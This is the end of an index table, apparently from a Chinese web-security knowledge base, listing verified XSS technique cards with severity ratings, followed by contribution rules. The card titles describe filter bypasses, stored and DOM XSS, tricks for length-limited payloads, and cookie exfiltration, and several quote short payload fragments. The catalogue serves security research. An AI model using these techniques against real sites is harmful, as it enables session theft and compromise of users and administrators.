| [资料修改接口 userdatachange 原样入库 + 后台用户查看页原样渲染：前端 XSS 过滤器挡不住存储环节，二阶存储型 XSS 打管理员](web-generic-xss-profile-update-second-order-admin-stored.md) | verified | medium | 2026-12-16 |
| [跨域 iframe 链把孙帧导航到攻击者同源再改其 name：向中间页面 window 注入命名属性全局变量实现未定义变量劫持](web-generic-xss-cross-origin-iframe-name-global-variable-hijack.md) | verified | medium | 2026-12-15 |
| [跨源 iframe marginwidth/marginheight 注入子文档 body 属性：对 body 属性求值的页面形成 DOM XSS](web-generic-xss-iframe-marginwidth-body-attribute-eval.md) | verified | high | 2026-11-21 |
| [路径段先 Base64 再解码成 HTML 直接输出：请求里看不到标签，绕开只查原文的过滤与日志审计](web-generic-xss-base64-path-decode-html-unescaped.md) | verified | medium | 2026-11-09 |
| [路径段原样回显导致反射型 XSS（SVG onload）](web-generic-xss-path-segment-reflected-svg.md) | verified | high | 2026-11-05 |
| [跳转 URL 合法性校验用 indexOf 子串或未锚定正则：拼 //http 让 javascript: 伪协议通过校验成 DOM XSS](web-generic-xss-redirect-url-check-indexof-regex-bypass.md) | verified | high | 2026-12-16 |
| [输入在过滤前被 HTML 解码一次：单次实体编码被还原命中 javascript 黑名单，二次 HTML 实体编码在评论区绕过并存储型执行](web-generic-xss-double-html-entity-decode-before-filter-bypass.md) | verified | high | 2026-11-22 |
| [输入统一转大写时的 XSS 绕过：HTML 数字实体保护 JS 关键字，ſ 经 Unicode 大写折叠拼出 <script>](web-generic-xss-uppercase-transform-entity-long-s-bypass.md) | verified | high | 2026-11-14 |
| [输出层 stripcslashes 解码 \xHH：输入用十六进制转义写标签绕过入库过滤，输出反转义后成为存储型 XSS](web-generic-xss-output-stripcslashes-hex-escape-stored.md) | verified | high | 2026-12-14 |
| [过滤顺序缺陷：先 replace(prompt→alert) 再删单引号，prom'pt(1) 在引号被删后重新拼回 prompt(1)](web-generic-xss-quote-strip-after-keyword-replace-rejoin.md) | verified | high | 2026-12-17 |
| [运算符充当 JS 表达式注入载体：乘号/加减/in/instanceof 在双输出点与符号黑名单下构造 XSS](web-generic-xss-operator-expression-injection.md) | verified | high | 2026-11-09 |
| [邀请/推荐链接的隐藏参数挖掘与属性注入 XSS：搜索引擎 dork site: 枚举同端点其他参数，v 参数原样拼进 content="…/anniversary_1.png" 属性，引号闭合注入新标签](web-generic-xss-invite-referral-hidden-param-attribute-injection.md) | verified | high | 2026-12-20 |
| [邮件发送到 Slack 的 HTML 正文未过滤：files.slack.com 以 text/html 直接回显形成存储型 XSS 与载荷托管](web-generic-xss-email-to-slack-files-stored-xss.md) | verified | high | 2026-11-21 |
| [邮件发送验证页 email 反射进属性：HTML 实体 &#34; 绕过双引号过滤，/ 分隔属性注入 onmouseover 或 hidden input accesskey+onclick](web-generic-xss-email-html-entity-quote-attribute-injection.md) | verified | medium | 2026-12-17 |
| [邮箱字段只做 FILTER_VALIDATE_EMAIL 校验并原样回显：用 RFC 822 引号包裹 local part 的合法邮箱 "<svg/onload=alert(1)>"@x.y 通过校验触发 XSS](web-generic-xss-email-filter-validate-quoted-localpart-svg-xss.md) | verified | high | 2026-12-17 |
| [错误页原样回显可控方法名/请求参数名：Spring UnsatisfiedServletRequestParameterException 等触发反射型 XSS](web-generic-xss-error-page-method-parameter-name-reflect.md) | verified | medium | 2026-11-17 |
| [长度受限 XSS 复用页面 hash 变量：javascript:eval 模板串拼单引号 + %2b 编码加号，25 字符执行 location.hash 载荷](web-generic-xss-length-limit-page-variable-hash-eval.md) | verified | high | 2026-12-19 |
| [长度受限 XSS 的正则字面量 URL 压缩：import(/\host/) 经 RegExp toString + 反斜杠归一化，Chromium 动态 import 加载外部 JS](web-generic-xss-length-limit-regex-url-import-chromium.md) | verified | high | 2026-12-19 |
| [长度受限 XSS 的正则字面量 URL 压缩：jQuery $.getScript(/\host/) 加载并全局执行外部 JS](web-generic-xss-length-limit-regex-url-jquery-getscript.md) | verified | high | 2026-12-19 |
| [长度受限 XSS：jQuery <= 3.0 下 $.get(/\host/) 按响应 Content-Type: text/javascript 自动执行外部 JS](web-generic-xss-length-limit-regex-url-jquery-get-content-type.md) | verified | high | 2026-12-19 |
| [长度受限的 href javascript: 链接用 eval(name)：借 window.name 跨源携带外部 JS 加载代码（21 字符）](web-generic-xss-length-limit-href-js-uri-eval-name.md) | verified | high | 2026-12-19 |
| [长度受限的 script 注入点用 eval(name)：借 iframe name 携带任意长 JS 载荷](web-generic-xss-iframe-name-eval-name-length-limit.md) | verified | high | 2026-11-15 |
| [隐式全局变量使前端白名单校验失效：未声明的 page 被赋值为 location.hash，window.open 打开 javascript: URI 触发 XSS](web-generic-xss-implicit-global-whitelist-bypass-window-open.md) | verified | high | 2026-12-14 |
| [静态分析 HTML 报告 XSS：把 <img src=x onerror=...> 写进源码文件名，RATS 生成 HTML 报告原样列出文件名即在审计方浏览器执行脚本](web-generic-xss-static-analysis-html-report-filename.md) | verified | high | 2026-12-20 |
| [页面加载 AMP 运行时时借 amp-pixel 组件：CLIENT_ID(FLAG) 宏替换读取同名 cookie 拼进请求 URL 外带](web-generic-xss-csp-amp-pixel-client-id-cookie-exfil.md) | verified | low | 2026-12-16 |
<!-- AUTO-INDEX:END -->

## 新增规范

- 一张卡只描述一个场景/技巧，文件名使用英文 kebab-case。
- frontmatter 必填字段见 `PLAN.md` 第 6 节。
- 新增前必须运行 `python tools/kb.py dedup --draft <file>`。
- 写完后运行 `python tools/kb.py validate`。
